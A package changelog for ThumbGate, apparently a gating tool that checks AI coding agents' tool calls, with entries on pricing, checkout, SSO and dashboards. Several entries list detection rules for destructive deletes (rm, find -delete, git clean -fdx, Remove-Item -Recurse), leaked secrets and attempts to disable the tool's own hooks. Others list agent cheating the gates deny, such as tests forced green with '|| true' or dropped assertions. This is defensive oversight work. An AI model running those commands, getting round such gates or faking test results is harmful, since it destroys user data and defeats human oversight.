- 785176a: Expose the agentic prompt pipelines as MCP tools: `graphrag_traverse` (schema-first, read-only Neo4j ReAct loop; reports `unavailable` without NEO4J_URI, neo4j-driver or model credentials), `route_workload` (Claude/Gemini routing decision) and `trim_context` (just-in-time context compaction). Routing and trimming stay deterministic unless `useModel` is true.
- ce55de7: Add `scripts/agentic-prompt-pipelines.js`: an executable GraphRAG ReAct traversal loop (schema-first, read-only Cypher guard, READ-session Neo4j adapter, 3-attempt fail-safe), a Claude/Gemini expert router with deterministic pre-routing and validated JSON decisions, and just-in-time context trimming with verbatim anchor retention.
- 65e2a48: Harden Apple and Google SSO login CSRF checks (`Origin`/`Sec-Fetch-Site` + `thumbgate_sso_state` cookie binding), tighten AST design self-correction path/CSS confinement, and add `POST /v1/boost/evaluate` plus `POST /v1/decisions/subq-snap` (`subq-snap-1.2` SystemOne zero-overspend decision routing).
- 060a90b: Billing portal routes (`GET /portal`, `/billing`, `POST /v1/billing/portal`) now open a Stripe portal only with proof of ownership (API key or checkout session id). A bare email or customer id, and a caller-supplied return URL, are ignored.
- 194e117: Add 30-day agent governance register (`thumbgate agents --json`, editable owner, unregistered agent detection, and dashboard card).
- 84c234a: fix(checkout): send a requester that opens a second checkout link within 20 seconds to the no-session confirm page, tag every Stripe session with its server entry route, and break the Stripe checkout diagnostic down by site, CTA and entry route for the last 30 days
- 98a89cf: Turn the signed-in dashboard `#upNextCard` into a single `Finish setup` bar shown until the user's first PreToolUse gate block is recorded, linking to `npx thumbgate quickstart` (`/install#quickstart`) with the built-in safety rule pack + Free-tier block rules reward, and hiding automatically once the first block is recorded.
- a637424: Add free-tier limit "Talk to us" operator intake queue lead button and day-0 two-button signup welcome email behind the Resend mailer with test/owner recipient filtering.
- 9147914: Make dashboard gate rows and flow steps explain their behavior, and show honest local-data guidance when hosted activity is missing.
- 69d0161: Keep signed-in dashboard feedback totals and review activity on the same human feedback scope. Explain empty hosted feedback, link to the supported local dashboard command, and show the actual data refresh time.
- 0a24e85: Hide the dashboard sign-in button and sign-in helper copy once authenticated while preserving email, `Log Out`, and `Connected` state, and add Dayglass Today-style `Up next` card, real `blocked today / warned today / active gates` status chips, per-reply chat model & privacy route badges, and real on-device lesson storage size footer.
- d3e5ebc: `dispatchWorkload` in `scripts/agentic-prompt-pipelines.js` now fails over across providers (Claude <-> Gemini) when an expert call errors or its output fails an optional `validateOutput` schema check (`requireJsonObject(keys)` helper included). Fallback hops are capped per dispatch (default 2, hard max 3) and skipped when the prompt won't fit the fallback expert's context; every attempt is returned in `attempts`.
- 7ce26a8: fix(doctor): a host (non-container) runtime is now an advisory instead of a readiness warning, so `npx thumbgate doctor` exits 0 on a fully wired developer machine
- 28378ca: Record the 2026-11-12 design-doc drift report and correct three stale non-pricing docs. The goldfish gate fix is in PR 5028.
- 22c5a8c: Require a fresh reviewer session before an Elephant-Goldfish pass. Host instructions and lesson logs stay out of that packet. A second re-audit, an unranked finding, a write tool, a skipped stage, or a comprehension read of anything but the target fails closed.
- 58104fc: Call the six strategies from the October 28 self-sent notes on every pre-tool check. A normal tool call is allowed. A payload that carries a raw secret, a production table change without an ephemeral branch, a service-role key, disabled row-level security, an unbounded destructive command, or an unbound assume-role is denied.
- 6e77323: Replace unsupported enterprise guarantees with the approved supported-workflow scope and enforcement limits.
- bdd9d44: Remove unexpanded template placeholders from the static enterprise page.
- 874e7ac: Restrict financial-control detection so browser/computer-use clicks and form actions are economic only when the page/tab URL (including recorded BrowserOS navigate/tabs-new page IDs in the ThumbGate runtime dir) or control text indicates a spend surface or purchase, and keep Bash commands non-economic across both `financial-control-plane` and `workflow-sentinel` unless invoking a payment/billing API or CLI.
- 1615f2a: Fix hosted dashboard "Finish setup" false positive for Pro/Team accounts and CLI-activated accounts, report one-time `first_block` activation events from CLI/hooks to `/v1/activation/first-block`, and backfill existing telemetry CLI activations and owner accounts.
- 0663b46: feat(finops): add 90d analytics window, scale bounded telemetry tail budgets (8MB-64MB), hydrate missing journey IDs from HttpOnly cookies, and infer deterministic campaignVariant on checkout starts
- f6baec7: Let CFO reports finish writing to stdout before the CLI exits so piped JSON remains complete.
- 313ea87: Fix checkout conversion telemetry by distinguishing unpaid handoff clicks from paid order confirmations, and expose self-serve customer billing portal routes.
- ebcfbdf: Extend `workflow-sentinel` destructive-delete detection (`destructive_delete`, warn by default) to cover `find ... -delete`, `find ... -exec rm`, Windows `rmdir /s` / `del /s` / `rd /s`, PowerShell `Remove-Item -Recurse`, `git clean -fdx`, and delete commands targeting unset or empty variables (`$T`, `${T}`, `"$T/"`), plus Codex/Windows shell tool-name and argv canonicalization in `gate_check`.
- f663728: Route `/go/diagnostic-499` and `/go/diagnostic-direct` to `/diagnostic` instead of returning HTTP 404 for README and newsletter `$499` Setup Sprint links.
- 6072c59: Stop classifying ordinary/OAuth browser clicks and quoted Bash prompts as economic actions in `financial-control-plane.js`, while keeping payment/checkout controls and payment provider CLI/API charges fail-closed.
- f862e92: Restrict `self-protect-config` and `self-protect-hooks-disable` Bash matching to actual file mutations (redirects, `sed -i`, `cp`/`mv`/`rm`/`tee`/`truncate` targeting protected paths) and `Edit`/`Write`/`MultiEdit`/`NotebookEdit` protected targets, allowing read-only commands (`ls`, `cat`, `grep`, `git diff`) and heredocs writing to unrelated files.
- f9f336f: fix(checkout): replace static Pro Payment Links with dynamic $19/mo & $149/yr Stripe Checkout Sessions, route /pricing self-serve Pro CTAs to 1-click /go/pro-direct, clarify Pro line-item value copy, and block phantom emailless/bot sessions on the Cloudflare Worker /billing/checkout route
- dd6211f: Publish the founder-only 30-day gate audit at /guides/founder-30-day-proof. It counts 15 real blocked tool calls and does not present them as a customer case study.
- 8b02c9a: Add `thumbgate proof --days 30 --json` so the 30-day blocked-action count is reproducible and excludes test, cron, and diagnostic noise.
- 66dc48e: Add Capital One Databolt / Gartner 2026 AI risk & business-value governance controls: Luhn-valid and referential source format-preserving tokenization (`tokenizeDeepAtSource`, DPO `tokenizeAtSource`, field-level detokenization audit trail), Inference-Paradox & public cost-exhaustion circuit breaker (`evaluateInferenceParadoxGuard`), and anti-bypass Agentic Governance System of Record with Shadow AI, Dark AI, AI Custodian, and NIST 2030/2035 PQC countdown (`evaluateGartnerAgenticGovernanceRecord`).
- 1095cb2: Add the `evals/graphrag-moe-jit` eval: the existing GraphRAG ReAct loop, Claude/Gemini router and JIT context trimmer run with a schema-first Cypher gate and the stdio MCP `gate_check` in front of every graph query. Registers `npm run test:graphrag-moe-jit-evals`; no change to the published package contents.
- 28e4a91: Make /guide match the homepage and COMMERCIAL_TRUTH.md single-offer pricing. The guide no longer promotes the $1,500 sprint or the $3k/$15k/$10k service prices; its paid next step is the $499 Setup Sprint, named the same way as on the homepage.
- 15e1ec5: perf(hooks): inject recent-corrections and recurring-pattern context once per session unless it changed, cutting repeated hook input tokens
- 4bad799: Confine hosted customer feedback, learned rules, searches, team metrics, exports, jobs, and live events to the authenticated tenant. Preserve local and administrator storage defaults.
- 6895d14: Update `scripts/thumbgate-inbox-sentinel.js` and `AGENTS.md` to classify inbox threads into six exhaustive dispositions (`REPLIED`, `DRAFTED_FOR_APPROVAL`, `NO_REPLY_NEEDED`, `WAITING_FOR_INFORMATION`, `BLOCKED`, `OPTED_OUT`) with send-by-default for ordinary business correspondence, approval-exception rules, mail-provider send confirmation tracking, runtime JSONL disposition ledger, and end-of-cycle reporting.
- 0816198: Harden inbox disposition sentinel with recipient-scoped threadKey dedup, external CC/BCC thread-participant validation, opt-out precedence over non-corporate blocks, and sendEligible clearing on confirmed sends.
- 3fb1416: Queue Mac dispatch with invisible issue-body markers instead of the ready-for-agent, agent-done, agent-claimed, and agent-blocked labels.
- aa304ed: Recall a ThumbGate lesson when the call is in this repo and either the tool name or a command term matches. A push, a merge, and a health check can surface the branch-protection and deploy lessons again.
- 5ac616c: Inject a prior lesson only when it matches the current tool call and repo, and stop storing raw transcript fragments as lessons.
- 6550e57: Refuse live Stripe Checkout for fixture emails, including plus-tags and every acme.io or acme.com mailbox, and do not send those addresses to a Payment Link.
- a017c43: Lead the homepage and dashboard Log in views with "Continue with Google" (and "Continue with Apple" right below when configured), remove the "ProKey" label, and move manual Pro/API license key entry behind a collapsible "Have a Pro license key?" link.
- 7d78494: Wire Lovable active self-correcting AST design engine (HTML/JSX state-machine + CSS AST, HSL hue-preserving WCAG solver, hash-anchored inline edits, CSS overrides, and Tailwind adjustments) across ThumbGate's PreToolUse hook pipeline, MCP `gate_check` & `suggest_fix`, enterprise guardrails, and hosted `POST /v1/design/self-correct` on `thumbgate.ai`.
- 28f4ecd: Add a cloud-to-Mac dispatch loop (`scripts/mac-dispatch-loop.js`) that runs open `ready-for-agent` GitHub issues through `claude -p` on a Mac under the owner's own permission settings, with cross-machine claim locking, allow-listed authors and folders, redacted evidence comments, and `agent-done`/`agent-blocked` labels. Adds a launchd installer, an optional Working directory field on the Ready for Agent issue template, and docs/guides/mac-dispatch-loop.md.
- 0e7a111: feat(rrsi): the Elephant/Goldfish sanctuary spec gate now runs the McKinsey AI-coding operating model audit (1-2 day loops, P90 golden references, skill cap, WCAG AA and air-gap DLP, token ROI, $0 outbound spend) and blocks on its finding codes
- 2762712: feat(governance): add static MCP database config lint script (not wired into the CLI)
- 1b2f15b: Refuse to open a live Stripe Checkout session for probe, audit or health-check requests, so automated runs no longer show up as abandoned checkouts.
- 7d292a7: Sell the $499 diagnostic under one name, Setup Sprint, with the promise, supported-failure criteria and refund condition at the top of the pricing and diagnostic pages.
- e460f03: Add interactive 1-click first-block onboarding sandbox on /dashboard, stateless POST /v1/onboarding/try-block endpoint, and first_blocked_tool_call activation telemetry to eliminate the onboarding-to-aha activation drop-off.
- 2729660: Add NVIDIA OpenShell formal policy boundary prover & proposal risk advisor, Adobe Creative/GenStudio non-destructive layer and cross-brand adherence guards, and Lovable inline CSS/Tailwind self-correcting design engine (`thumbgate policy-prove` and `thumbgate design-fix`).
- 76b8d1c: Add the owner-only read-only admin API and route (part 2 of the owner admin split).
- d424212: Add the owner-only read-only admin page (part 3 of the owner admin split).
- 8d8a6b4: Add an owner-only read-only administration page using verified SSO sessions, bounded data and Stripe reads, and shared classified revenue summaries.
- 5b6196e: Grant Enterprise operator/admin session entitlement via `THUMBGATE_OWNER_EMAILS` on Google and Apple SSO sign-in, and suppress "Get Pro" / upgrade upsells across `buyer-intent.js`, `/lessons`, and `/dashboard` for authenticated Pro and Enterprise sessions.
- 375a2b0: Add a paid-user `Log in` navbar drawer on `public/index.html` that exchanges a Pro or operator API key once via `/v1/auth/session` for an opaque `HttpOnly; Secure; SameSite=Lax` session cookie and restores `/dashboard` sessions from that cookie without browser storage.
- aa50db7: Add `pr-size` required check workflow (<= 1,000 changed lines excluding `package-lock.json` and generated files) and wire it into `config/main-branch-ruleset.json`.
- b1da76d: Add daily stale PR sweeper workflow and `pr:manage --sweep-stale [--dry-run]` mode to close non-draft PRs with required checks red >24h and drafts idle >3d while preserving branches and skipping `dependabot/*` and `trunk-merge/*`.
- e014bc6: When a free capture or rule cap is hit, the CLI and dashboard name the repeat Pro would have blocked.
- b868620: Remove the $15,000 / $10,000 public pilot pitch from /pro so the page shows the same offers as the rest of the site: Free, Pro $19/mo, and the $499 sprint.
- 6837b42: Block pasted passwords, private keys, and API keys in `UserPromptSubmit` prompts (`scripts/prompt-guard.js` and `hook-auto-capture`) with a plain-English Keychain warning, `THUMBGATE_PROMPT_SECRET_GUARD=off` opt-out, redacted runtime ledger telemetry (`type`, `serviceGuess`, `time`, zero secret values) surfaced on the dashboard, and prompt-hook parity across Codex/Forge/Claude adapter configs.
- c06f091: docs(readme): route Pro CTAs through /go/pro-direct and Workflow Hardening Sprint CTAs through /go/diagnostic, keeping existing utm params
- 701acea: Write each thumb as one scrubbed sentence, with the claim it corrected, into a private recent-thumbs file a fresh run can read. The public repo keeps only the pointer.
- 044147b: Release checks now verify thumbgate.ai, the host customers use, instead of thumbgate-production.up.railway.app, which is a separate Railway deployment that rebuilds at a different time.
- d04d085: Apply approved supported-workflow headline, fit-first links and illustrative example labels while preserving the current single-offer site.
- 3c5dfee: Remove the deprecated `/broker-audit` static page and `/v1/intake/broker-audit` API intake route so ThumbGate serves only AI agent governance surfaces.
- ab6750f: Remove all real-estate and tax-deed offers, routes, and references from ThumbGate, and add hard-blocking PreToolUse and social publisher guardrails plus regression tests so outbound ThumbGate channels never emit real-estate content.
- c71bccc: Renew Chrome WebMCP Origin Trial tokens for https://thumbgate.app and https://www.thumbgate.app through 2027-03-30 and emit the Origin-Trial HTTP response header on HTML GET/HEAD responses.
- 07056dc: Gate Google and Apple SSO buttons on configured OAuth client IDs, add `/v1/cloud/sso/callback` Google OIDC verification, persist auth sessions across redeploys, and fix dashboard Log Out to await session deletion and navigate to `/dashboard?noauto=1`.
- 579c5d0: Route one-time `/go/playbook-999`, `/go/playbook-10`, and `/go/bundle-49` checkouts directly to Stripe Payment Links with instant credit-pack provisioning on `/checkout/success`.
- b54cf9c: Scope PreToolUse lesson retrieval to current repository and drop transport transcripts
  - Enforce fixed-schema scope at capture time with repo/project resolution from `cwd` and git remote
  - Add repo-aware project filtering in PreToolUse hook and lesson retrieval, preventing cross-project context pollution (StockService/Dayglass/etc.)
  - Reject and demote transport transcript blobs carrying XML task runner tokens (`<task-notification>`, `<tool-use-id>`, etc.)
  - Add `scripts/project-scope.js` and `scripts/backfill-lesson-scopes.js` to backfill project scopes on existing memory logs

- 633ff63: Stop the revenue status from calling anonymous checkout sessions signups, and count email accounts separately.
- a655480: Single public price list: $499 one-time Managed Workflow Gate is the only promoted offer. Pro ($19/mo, $149/yr) removed from public buying path. /numbers marked noindex. Personal Gmail replaced with igor@igorganapolsky.com.
- 56f03da: Slim `CLAUDE.md` from 29,973 bytes (`origin/main`) / 34,163 bytes (working tree) to 6,905 bytes (`< 8 KB`) and extract detailed reference runbooks into `docs/agents/claude-reference-pack.md`.
- e8123e4: gate stats normalise the distinct-blocked count before printing; so-answer-cron writes the tracker header again.
- 1aaba04: Scan main with SonarCloud again, so pull requests are compared with current code instead of a June baseline.
- 7cc064e: Make 1-click SSO primary on the landing page and dashboard (tucking headless CLI/CI API keys into a secondary disclosure when OAuth is configured), complete Apple Sign-In OIDC `form_post` + ES256 client-secret + JWKS verification on `/v1/cloud/sso/callback`, and harden the AST design self-correction pipeline against untrusted file-path reads and oversized inputs.
- 20e761a: Add standard specification template (`docs/specs/TEMPLATE.md`) with the four Elephant sections (Problem, Technical Plan, Alternatives Rejected, Enumerated Files) plus Acceptance Checks, and add regression test enforcing standard structure on new specs.
- a9d5225: Show only the owner's own thumbs-up and thumbs-down counts in the status line, not feedback recorded by agents.
- 6521dd1: Fix statusline-meta.js personal tier resolution when operator.json is present and prevent secret-scanner generic_assignment false positives on code property accesses and function calls.
- 2f20d50: Label operator/creator license tier in `scripts/statusline-meta.js` as `TG Enterprise` instead of bare `Enterprise` so the Claude Code status line is clearly identifiable as the ThumbGate plan.
- dba8c3a: Stop agent and headless crawler checkout session creation on live `/go/*` redirect routes, block synthetic/probe/owner checkout emails on live Stripe keys, and exclude synthetic/agent/bot/sweep checkout sessions from funnel analytics.
- ea26b1f: Stop phantom Stripe checkout sessions from automated link scanners by requiring top-level navigation headers, and add abandoned checkout recovery consent.
- a331ed3: fix(diagnostic): explain why recent Stripe payment attempts did not finish (Payment Link, product, PaymentIntent error, charge outcome) with buyer emails masked for public CI logs
- 33c5acc: Upgrade pre-action decision, context curation, and document passage grounding to SubQ Snap 1.2 (`/v1/systemone`, `$0.04/1M` input, `$0` output, `384K` multimodal context, single-pass option-order invariance, and zero-outbound-spend free-credit guard) alongside the SaaS Business Mastery 10-10-10 geometric growth and Opt-and-Max value-chain gate.
- 0ea4c37: Refactor SubQ Snap 1.2 decision and module-router helpers to keep SonarCloud Cognitive Complexity below 15 and eliminate nested ternaries.
- 50cee15: Remove four unused content and social analytics scripts and lower the orphan-script ceiling to catch future unwired capabilities.
- e7d873c: Establish version 4.0 business goal contract and revenue scorecard in `docs/business/thumbgate-goal-contract.md`, establishing verified baselines from hosted telemetry, explicit assumptions for growth targets, and expected profit ranking for post-checkout interventions.
- 10b019e: Remove the broken "Landing Page" nav link from `/dashboard`, `/lessons`, and `/lessons/:id`, unify all three signed-in headers behind one shared `renderSignedInAppNav` renderer (logo linking cleanly to `/`, active `Dashboard`/`Lessons` tabs, GitHub icon), and prevent `preserveProjectQueryParams()` from rewriting `href="/"` links.
- d8343f4: Implement Stack Overflow for Agents (SOFA) verified lessons architecture:
  - Verification lifecycle tracking (verificationStatus, verificationCount, lastVerifiedAt, verifications array).
  - Verification-weighted lesson ranking and human-readable badges in retrieve_lessons.
  - Up/down community voting on lessons with demotion when downVotes > upVotes until re-verified.
  - Stale lesson marking (>30 days marked stale: true, formatted [STALE], never deleted).
  - Search-before-solving exact error text lookup seeded with E2E_BASE_URL fix.

## 1.39.1

### Patch Changes

- Fix PreToolUse false-positive edit blocks, isolate SO cron gate examples from live telemetry, report lifetime blocks separately from repeat blocks in gate-stats, and reconcile failure diagnostic totals.
- Add unified 3-tier agentic graph RAG, decisive DPO distiller, and Spotify Confidence MCP pre-action governance diode.
- Add Zero-Cost Antigravity (`agy`) GitHub Issue Mailbox & Forensic Domain Alias Governance (`evaluateAntigravityZeroCostMailboxAndDomainGovernance`) and InfoWorld Anti-Pareto-Trap Model Routing Switchyard Guard (`evaluateModelRoutingParetoTrapGuard`).
- Add cancellation recovery links and route dashboard and lessons Pro CTAs directly to Stripe checkout.
- Show the $9.99 playbook and the $49 bundle on the Pro checkout page, next to the $19/mo Pay button. The receipt email stays required.
- Count a human Pay hop to Stripe as one checkout click, and keep the receipt email as the quieter path on the Pro interstitial.
- Keep a playbook in git, refuse zero-touch on the first cycle, and require a backup hash plus explicit approval before a structural self-edit.
- Add Dream Mode memory consolidation engine (Anthropic Auto Dream inspired) and CUDA-inspired parallel gate batch evaluation. Dream Mode provides 4-phase memory consolidation (orientation → gather signal → consolidation → prune & index) with read-only safety boundary and dual-gate triggering (24h + 5 sessions). CUDA Gate Batch maps the CUDA thread/memory hierarchy (grid → blocks → threads, global/shared/thread-local memory) onto ThumbGate's PreToolUse gate pipeline for sub-0.5ms parallel evaluation with hot-cache acceleration.
- feat: add EGM self-improvement hooks
- fix(mcp): add email-triage MCP server
- Ignore the non-required Entire Gates check when deciding whether a pull request can enter the Trunk queue.
- Ask for a reason chip before a feedback note is sent, and keep the optional detail on that same note.
- Deny an agent from claiming a change is non-breaking while it drops a column, public export, or config key, from dismissing a finding as a false positive with no comment, from naming the missing test cases and writing only the happy path, and from rerunning a failed pipeline without a cause.
- Rename the $499 buyer offer to Setup Sprint, make Install free the only nav button, and move pricing out of the homepage hero.
- Replace the homepage hero emoji with vector thumbs, and state on click that one thumbs-down promotes a warning.
- Ask for last quarter's incidents, hours, and hourly cost on the pricing page, then point that product at the existing Pro or $499 checkout.
- Deny a test edit that drops or skips an assertion, a test command forced green with `|| true`, and a retry of publish, login, checkout, reset, or clean.
- Override glob and minimatch under c8's test-exclude to fixed versions so the npm audit step passes (GHSA-3g3m-2fjr-6pw4).
- Run the quote and done-check on the spend hook, the pre-tool gate, and the task-outcome ledger. A worker cannot mark its own goal done, and the agent cash cap stays $0.
- An open loop counts only with its task, original source, one next step, and a status. A second name is not a security boundary. Sending, buying, cancelling, booking, and account changes stay unexecuted.
- Send homepage Pro clicks straight to the $19/mo Stripe checkout, make the email-wall skip link the first button, and name the Claude, Cursor, VS Code, Codex, Grok, and Hermes install paths.
- Decide one org action against a single policy group before it runs: model catalog, usage limit, marketplace installs, trusted devices and networks, sensitive words, IM channels, and an exportable admin, user, or AI audit. Training use stays off unless the action is bring-your-own-key and the policy allows it. This does not buy seats, call Alibaba Cloud, or install DingTalk, WeCom, or Feishu.
- Deny the next edit, commit, or push after swarm-claim.py exits 3, including a failed shell on PostToolUseFailure, and only for that session. Deny a second Teams send on the same point after the first send succeeds. Deny `az repos pr update` that publishes a draft before another person has reviewed.
- Add Shreya Shankar & Tristan Handy (dbt Labs / Data Agent Bench) data-agent semantic layer, SQL pushdown, Criteria Drift row-by-row calibration, and AI SQL token-burn guardrails.
- Deny an agent from publishing a tailnet node to the open web, opening Tailscale SSH, pasting a database password, or adding an accept grant that has no name and expiry.
- Document Tencent Cloud CVM (SA5/SA9 in ap-hongkong & ap-singapore) + Tencent Hunyuan (Hy-Memory-30B-A3B) infrastructure and update LinkedIn profile URL.

## 1.39.0

### Minor Changes

- 0e2cda9: Integrate ActiveSaddler curriculum non-stationary bandit learning, WinDbg empirical evidence diagnostics, Gaming AI agent infrastructure playbook, and Strands Box Dogwood containment with multi-harness RL invariants. Bump package bundle ratchet from 597 to 607 for the 10 newly packaged runtime and distribution files.
- 927e6c1: Integrate Fiddler AI control plane honesty (FORMAT steal) providing a unified two-layer control plane across Creation (coding agents) and Production (enterprise runtime agents), an Evaluation Trust Tax TCO calculator ($0 token cost on CPU vs Fiddler $0.002/trace SaaS tax), and sub-millisecond Centor-Diode multi-stage discriminant pre-action firewall.
- f2927ed: Add Nvidia Agent Knowledge Foundation ontology/ACL gates, Capital One Databolt vaultless format-preserving tokenization, vLLM Wide-EP/EPLB AgentX economics, Microsoft Work IQ Retrieve contract validator, Gergely Orosz AEO backlink guard, Microsoft Foundry Browser Automation GA governance, Gaetano Agent Reliability v1 5-detector Detect-to-Enforce bridge, and Paper Instruments Ultramarine 1 Flash rubric grader.
- dd796ed: Recover the opt-in lesson graph with complete memory-scope isolation, correction lineage, and canonical feedback counting. Invalidate compiled Reliability Gateway guards when graph identity or the requested scope changes.
- d138aa1: Bridge Ed25519 signed license entitlements in `scripts/license.js`, fix the deprecated Stripe `payment_method_types` HTTP 400 error in `scripts/billing.js`, and add the 2026 SaaS 8-Moat (`saas-moat-honesty`), Claude Code Routines (`claude-routines-honesty`), Herdr 5-pillar (`herdr-civilization-honesty`), Strands Decider 2B (`strands-decider-honesty`), LaunchVideo.io (`launchvideo-honesty`), Google Cloud TorchTPU (`torchtpu-honesty`), AllenAI FairStress (`fairstress-honesty`), IBM Granite Switch 4.1 (`granite-switch-honesty`), HuggingFace ML Intern (`ml-intern-honesty`), PyTorchCon NA Oct 2026 `MemT-1.0`/`llm-d 1.0`/`DeepInfer`/Flash-Abstention (`pytorchcon-2026-honesty`), and Cognition Devin Fusion (`devin-fusion-honesty`) governance rails.
- 5895d84: feat(governance): implement Siren MCP marketing diode and autonomous campaign policy pack
- 168b061: Implement Vulnerability Pre-Action Diode and Enterprise Triage ROI Calculator (WHOOP/TNS pattern) replacing 3-day manual vulnerability triage with sub-5ms pre-action interdiction.

### Patch Changes

- 6d5a43d: Steal Wisdom.ai context-as-product FORMAT: lint agent packs (goal, constraints, sources, freshness, verifier) with consumer=agent and wrongFit including wisdom_ai. Never clone ACE/Foundry/OSI.
- d21e46c: feat(cli): wire armor-compile and profound-aeo subcommands into bin/cli.js
- 81f1f95: Make the buyer demo fail when required CLI, learning, or MCP proof is missing or contradicted. Keep the MCP client connected until the matching response arrives, and label intentionally skipped sections unverified.
- 01b19cc: Improve `/checkout/pro` and `/pricing` conversion flow by dynamically preserving customer email in direct checkout links and bundling buyer intent tracking.
- 6d5a43d: Steal Visual Studio coverage FORMAT (baseline gaps, skip no-behavior files, remeasure the same scope) onto `scripts/test-coverage.js` via `coverage-gap`. Never clone Test Agent. Never 100%.
- 91cde1a: Add NVIDIA arXiv:2610.10478 Decisive-Step Evaluation rail. Isolates the first code edit in an agent trajectory that flips the test suite from failing to passing, scores candidate models on decisive-action probability and Patch MCQ contrastive discrimination rather than noisy all-step averaging, and predicts post-training coding capability with Spearman rho = 0.964.
- 01b19cc: Allow manifest-only Dependabot dependency bumps to pass changeset checks cleanly without manual changesets.
- 1b9e185: Bump undici from 8.10.2 to 8.11.2 to keep the shipped build and test dependency set current under ThumbGate's audited release flow.
- 2d5f308: Bump dotenv from 18.0.1 to 18.0.4 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- 4bcffeb: Bump @google/genai from 2.23.0 to 2.24.0 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- f7f56d8: Bump @types/node from 26.6.2 to 26.6.3 in /workers to keep the shipped build and test dependency set current under ThumbGate's audited release flow.
- 035c9b4: Bump stripe from 22.6.2 to 23.0.0 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- d2746bc: Bump dotenv from 18.0.4 to 18.0.5 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- ac70659: Bump @google/genai from 2.24.0 to 2.27.0 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- e31d2d5: Bump @anthropic-ai/sdk from 0.128.0 to 0.131.0 to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- 1f88f77: Bump stripe from 22.6.2 to 23.0.0 in /workers to keep the shipped runtime dependency set current under ThumbGate's audited release flow.
- 57cb7ad: Bump @types/node from 26.6.3 to 26.6.4 in /workers to keep the shipped build and test dependency set current under ThumbGate's audited release flow.
- 840c4b7: Bump @cloudflare/workers-types from 5.20260928.1 to 5.20261006.1 in /workers to keep the shipped build and test dependency set current under ThumbGate's audited release flow.
- 0d5e6c3: fix(mailer): enforce verified business identity `igor@igorganapolsky.com` and eliminate silent sandbox fallback
- db8497c: Add arXiv:2610.11655 Harness Evolution Ceiling & Failure Composition rail (diagnose-then-intervene protocol). Labels failed trajectories by the first signal that fires into process vs content failures, detects when harness evolution hits its ceiling (content failures >= 80%, process failures <= 20%), switches the lever to weight training (LoRA/distillation) or model tier escalation, partitions accepted edits into trainable behaviors vs runtime security controls, and guards omp.sh against prompt rule bloat.
- 59eded8: Isolate daily discovery publisher tests from repository state, credentials, and the shared vault. Keep local outputs staged until Dev.to returns a valid publication receipt, so staging does not suppress retries. Hold retries, including forced runs, when Dev.to returns an ambiguous receipt until the remote outcome is reconciled.
- 44ec36d: feat: add 24/7 Omni-Channel ML Bandit, 3-Tier Agentic Graph RAG, and SHA-256 Attestation Ledger across LinkedIn, Reddit, X, Skool, ZyVOP, and HackerNews
- 4595513: feat: add OpenRouter Armor local ZDR/HIPAA fallback diode and Profound AEO/Intelligent UI attribution engine
- 43b6594: Serve `/operator-framework`, add Apple Minions (arXiv:2610.12970) & System-One UMA routing (`scripts/apple-minions-idle-compute-steal.js`), UCP Agentic Checkout Diode (`scripts/ucp-agentic-checkout-diode.js`), Hotdata DB vector store adapter (`adapters/hotdata/`), and OpenFinance Wealth Advisor (`scripts/wealth-freedom-advisor.js`).
- 22a29e6: Add the /operator-framework page (done-for-you Sprint Diagnostic, Turnkey Setup, Managed Retainer, Pro mention, and a 30% Agency Partner Program) with /go/operator-\* checkout redirects, catalog entries for the Turnkey and Retainer prices, a sitemap entry, and a /pricing nav link.
- 3c3361c: Accept Railway API tokens in deployment policy and select one credential class in the deployment workflow so a stale project token cannot override API authentication.
- 6d5a43d: Recover four preserved features on current main. Package three CLI modules and their skill packs plus session interactivity metrics, adding seven runtime files. Raise the measured package file ceiling from 612 to 619 and the unpacked size budget from 9.16 MB to 9.25 MB. Preserve the current package contents and existing tests.
- 6d5a43d: Steal Bolt Forge session-export FORMAT (per-session opt-in, secret strip + seeded tests, operator DENY vs research, already-exported irreversible) onto secret-redaction.js. Never clone Forge. Never 50×.
- 6d5a43d: feat(metrics): measure what the user waited, not what the server was busy for

  Adds `src/session-interactivity.js`, implementing the two rates NVIDIA's
  SemiAnalysis AgentX methodology reports side by side:
  - **Standard Interactivity** — "output tokens divided by the elapsed time from
    the first token to the last"
  - **E2E Normalized Interactivity** — "average output-token rate per user over
    the full request, calculated by dividing total output tokens by the time from
    request submission to final-token delivery"

  Standard starts the clock at the first token, so queue time, scheduling, and a
  runner that has not claimed the work yet are all invisible to it. **The gap
  between the two rates is user wait the system does not currently count.**

  ## Why this is not theoretical

  2026-08-25, production: a task was created 17:34:08Z and completed 17:34:53Z.
  Execution was quick and the UI advertised a "90s lease", so every server-side
  measure said healthy. The user spent 45 seconds watching a spinner that read
  "Waiting for the fenced VPS runner to pick this up."

  Standard Interactivity scores that request at ~100 tok/s. E2E scores it at ~11.
  The test suite pins that ~9x divergence using the incident's real timestamps, so
  this class of defect becomes a number instead of a screenshot.

  ## Session-level, because agentic traffic is not request-shaped

  Also from AgentX: "Agentic sessions are long, stateful, and variable: they chain
  model calls, tool use, and growing context rather than following a fixed
  prompt-and-response pattern" — their sample session grows ~60K to ~400K tokens,
  and a single agentic request is cited at ~15x the tokens of ordinary chat.

  So the module aggregates whole sessions and **keeps tool gaps in the
  denominator**: a tool call the user waits through is wait, whoever executes it.
  A serving stack does not get to subtract offloaded time from its own score.

  Also included:
  - `contextGrowth` — reports first/last prompt tokens and the growth factor,
    which a fixed 8K-in/1K-out benchmark cannot show.
  - `compareRuns` — refuses to compare two runs unless they replayed the same
    sessions in the same order. AgentX: "Because every system receives the same
    recorded traffic, observed differences reflect the serving stack rather than
    benchmark-specific tuning." Comparing over different traffic measures the
    traffic.

  ## Fails closed

  One unmeasurable turn makes the whole session `UNKNOWN`, never fast — measuring
  only the good turns would understate the wait, which is the original failure
  mode. A zero-length generation window yields a `null` rate rather than
  `Infinity`, since an unmeasurable rate is not an infinitely fast one.

  14 tests. Not wired into the dashboard yet; this lands the metric and its
  contract first.

  Note: this bumps the three npm file-count ceilings 512 -> 513 and the size
  ceiling 8.01 -> 8.03 MB (main sits at 99.9% of the old size limit). PR #3667
  makes the same +1 claim, so whichever lands second needs a one-line rebase.

- 2d18a6b: docs(policy): publish Siren marketing campaign posting policy pack and remediate npm audit findings
- e6cc404: fix(reliability): audit and fix SonarCloud S7727 multi-argument Array.prototype.map callbacks across scripts/ and src/
